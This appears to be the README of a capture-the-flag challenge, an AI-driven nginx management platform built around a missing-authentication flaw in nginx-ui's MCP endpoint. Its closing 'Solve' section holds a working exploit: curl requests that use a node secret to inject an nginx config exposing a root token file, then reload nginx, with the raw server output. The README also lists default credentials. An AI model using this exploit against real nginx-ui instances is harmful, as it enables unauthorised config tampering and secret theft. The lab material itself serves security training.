# ForgeMind — CloudForge AI Infrastructure Copilot
# CVE-2026-33032 Nginx UI Missing MCP Authentication

> AI-native nginx infrastructure management through conversational workflows.

ForgeMind is a full-stack, dockerized platform that lets engineering teams manage nginx environments, reverse proxies, SSL deployments, upstream routing, and service exposure using natural language powered by Claude.

---

## Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                     ForgeMind Platform                       │
│                                                             │
│  ┌──────────┐   ┌──────────┐   ┌──────────┐               │
│  │ Frontend │   │ Backend  │   │  MCP     │               │
│  │  React   │──▶│ Express  │──▶│ Server   │               │
│  │  Vite    │   │ + Mistral│   │ 14 tools │               │
│  └──────────┘   └──────────┘   └──────────┘               │
│       │               │               │                     │
│       │         ┌─────┴─────┐   ┌─────▼──────┐            │
│       │         │ PostgreSQL │   │ nginx-ui   │            │
│       │         │   Redis   │   │   Bridge   │            │
│       │         └───────────┘   └─────┬──────┘            │
│       │                               │                     │
│       ▼                         ┌─────▼──────┐            │
│  ┌──────────┐                   │  nginx-ui  │            │
│  │ Gateway  │                   │ (managed   │            │
│  │  nginx   │                   │  nginx)    │            │
│  └──────────┘                   └────────────┘            │
└─────────────────────────────────────────────────────────────┘
```

### Services

| Service | Container | Port | Description |
|---|---|---|---|
| `gateway` | `forgemind-gateway` | 80, 443 | Entry-point reverse proxy |
| `frontend` | `forgemind-frontend` | — | React UI (served via gateway) |
| `backend` | `forgemind-backend` | 4000 | AI orchestration API + WebSocket |
| `mcp-server` | `forgemind-mcp` | 3002 | MCP tool server (14 tools) |
| `nginx-ui-bridge` | `forgemind-nginx-bridge` | 3001 | nginx-ui API bridge |
| `nginx-ui` | `forgemind-nginx-ui` | 8080 | nginx management UI |
| `postgres` | `forgemind-postgres` | — | Persistent state |
| `redis` | `forgemind-redis` | — | Sessions, pub/sub, job queue |

---

## Quick Start

### 1. Prerequisites

- Docker Engine 24+
- Docker Compose v2
- Anthropic API key → https://console.anthropic.com

### 2. Configure

```bash
cp .env.example .env
# Edit .env and set:
# ANTHROPIC_API_KEY=sk-ant-your-key-here
```

### 3. Start

```bash
chmod +x forge.sh
./forge.sh start
```

### 4. Access

| URL | Description |
|---|---|
| http://localhost | ForgeMind UI |
| http://localhost/api | Backend API |
| http://localhost:8080 | nginx-ui management |

**Default credentials:** `admin@cloudforge.ai` / `Admin@1234`

---

## MCP Tools

ForgeMind exposes 14 MCP-compatible infrastructure tools:

| Tool | Description |
|---|---|
| `nginx_status` | Get nginx running state, version, uptime |
| `nginx_config_list` | List all managed config files |
| `nginx_config_get` | Read a specific config file |
| `nginx_config_modify` | Create or update a config file |
| `test_nginx_config` | Syntax-check configs (nginx -t) |
| `reload_nginx` | Graceful reload (no connection drops) |
| `restart_nginx` | Full service restart |
| `create_reverse_proxy` | Generate & deploy reverse proxy config |
| `create_upstream` | Configure upstream load balancer group |
| `list_upstreams` | List upstream groups |
| `list_certificates` | List SSL certificates with expiry |
| `provision_ssl` | Issue/renew Let's Encrypt certificates |
| `create_blue_green` | Blue-green zero-downtime deployment |
| `expose_service` | Expose service with access control |

---

---

## Directory Structure

```
forgemind/
├── docker-compose.yml        # Orchestration
├── .env.example              # Environment template
├── forge.sh                  # Management CLI
│
├── frontend/                 # React + Vite UI
│   ├── src/
│   │   ├── pages/
│   │   │   ├── Login.jsx
│   │   │   ├── Dashboard.jsx
│   │   │   ├── Chat.jsx      # AI Copilot interface
│   │   │   ├── Infra.jsx     # Infrastructure dashboard
│   │   │   └── Ops.jsx       # Operations audit log
│   │   └── lib/api.js        # API client
│   └── Dockerfile
│
├── backend/                  # Node.js API
│   ├── src/
│   │   ├── routes/
│   │   │   ├── auth.js       # JWT authentication
│   │   │   ├── chat.js       # Claude + agentic loop
│   │   │   └── infra.js      # Infrastructure API
│   │   └── services/
│   │       └── websocket.js  # Real-time events
│   └── Dockerfile
│
├── mcp-server/               # MCP protocol server
│   ├── src/
│   │   ├── index.js          # SSE + HTTP MCP transport
│   │   ├── bridge-client.js  # Bridge API client
│   │   └── tools/            # 14 infrastructure tools
│   └── Dockerfile
│
├── nginx-ui-bridge/          # nginx-ui API adapter
│   ├── src/index.js          # REST bridge + direct fallback
│   └── Dockerfile
│
├── nginx/
│   └── conf.d/               # Managed nginx configs (volume-mounted)
│
├── certs/                    # SSL certificates
└── docker/
    ├── gateway.conf          # Entry-point nginx config
    └── postgres-init.sql     # Database schema + seed
```

---

## Environment Variables

| Variable | Required | Description |
|---|---|---|
| `ANTHROPIC_API_KEY` | ✅ | Claude API key |
| `POSTGRES_PASSWORD` | recommended | Database password |
| `REDIS_PASSWORD` | recommended | Redis password |
| `JWT_SECRET` | recommended | Auth token secret |
| `NGINX_UI_TOKEN` | optional | nginx-ui API token (Settings → API) |
| `MCP_SECRET` | optional | Internal MCP auth secret |
| `CORS_ORIGIN` | optional | CORS allowed origin |

---

## Solve

### The llm was just a rabbit hole sorry 

```bash 
#### in terminal 1 
### inject config file
curl -X POST "http://localhost/nginx-ui/mcp_message?sessionId=db156c46-b608-4a96-ae22-377131ea4311" \
-H "Content-Type: application/json" \
-d '{
"jsonrpc":"2.0",
"id":40,
"method":"tools/call",
"params":{
"name":"nginx_config_add",
"arguments":{
"base_dir":"conf.d",
"name": "00-flag.conf",
"overwrite":true,
"content":"server {\n    listen 9000 default_server;\n    server_name _;\n\n    location = /flag {\n        alias /var/run/.internal-root-token;\n        default_type text/plain;\nadd_header Cache-Control \"no-store, no-cache, must-revalidate, private\";\n        add_header Pragma \"no-cache\";\n    }\n\n    location / {\n        proxy_pass http://127.0.0.1:9001;\n        proxy_set_header Host $host;\n        proxy_set_header X-Real-IP $remote_addr;\n        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;\n        proxy_set_header X-Forwarded-Proto $scheme;\n        proxy_http_version 1.1;\n    }\n}"
}
}
}'


### reload nginx 
curl -X POST "http://localhost/nginx-ui/mcp_message?sessionId=db156c46-b608-4a96-ae22-377131ea4311" \
-H "Content-Type: application/json" \
-d '{
"jsonrpc":"2.0",
"id":41,
"method":"tools/call",
"params":{
"name":"reload_nginx",
"arguments":{}
}
}'



### restart nginx
curl -X POST "http://localhost/nginx-ui/mcp_message?sessionId=db156c46-b608-4a96-ae22-377131ea4311" \
-H "Content-Type: application/json" \
-d '{
"jsonrpc":"2.0",
"id":42,
"method":"tools/call",
"params":{
"name":"restart_nginx",
"arguments":{}
}
}'
```


```bash
#### termianl 2
curl "http://localhost/nginx-ui/mcp?node_secret=8f061417-743c-43fd-8ef5-92fac1f2bf77"
event: endpoint
data: /mcp_message?sessionId=db156c46-b608-4a96-ae22-377131ea4311

event: message
data: {"jsonrpc":"2.0","id":31,"error":{"code":-32603,"message":"panic recovered in nginx_config_modify tool handler: interface conversion: interface {} is nil, not bool"}}

event: message
data: {"jsonrpc":"2.0","id":40,"error":{"code":-32603,"message":"nginx error: nginx: [emerg] a duplicate default server for 0.0.0.0:9000 in /etc/nginx/conf.d/00-main.conf:2\n exit status 1"}}

event: message
data: {"jsonrpc":"2.0","id":40,"result":{"content":[{"type":"text","text":"{\"content\":\"server {\\n    listen 9000default_server;\\n    server_name _;\\n\\n    location = /flag {\\n        alias /var/run/.internal-root-token;\\n default_type text/plain;\\n        add_header Cache-Control \\\"no-store, no-cache, must-revalidate, private\\\";\\n        add_header Pragma \\\"no-cache\\\";\\n    }\\n\\n    location / {\\n        proxy_pass http://127.0.0.1:9001;\\n        proxy_set_header Host $host;\\n        proxy_set_header X-Real-IP $remote_addr;\\n        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;\\n        proxy_set_header X-Forwarded-Proto $scheme;\\n      proxy_http_version 1.1;\\n    }\\n}\",\"file_path\":\"/etc/nginx/conf.d/00-flag.conf\",\"name\":\"00-flag.conf\"}"}]}}

event: message
data: {"jsonrpc":"2.0","id":41,"result":{"content":[{"type":"text","text":""}]}}

curl: (18) transfer closed with outstanding read data remaining
➜  forgemind git:(main) ✗ curl "http://localhost/nginx-ui/mcp?node_secret=8f061417-743c-43fd-8ef5-92fac1f2bf77"
event: endpoint
data: /mcp_message?sessionId=a0a58b7c-2fc4-435d-912a-3372d26ae7ad

curl: (18) transfer closed with outstanding read data remaining
```



*ForgeMind by CloudForge AI — Infrastructure as Conversation*
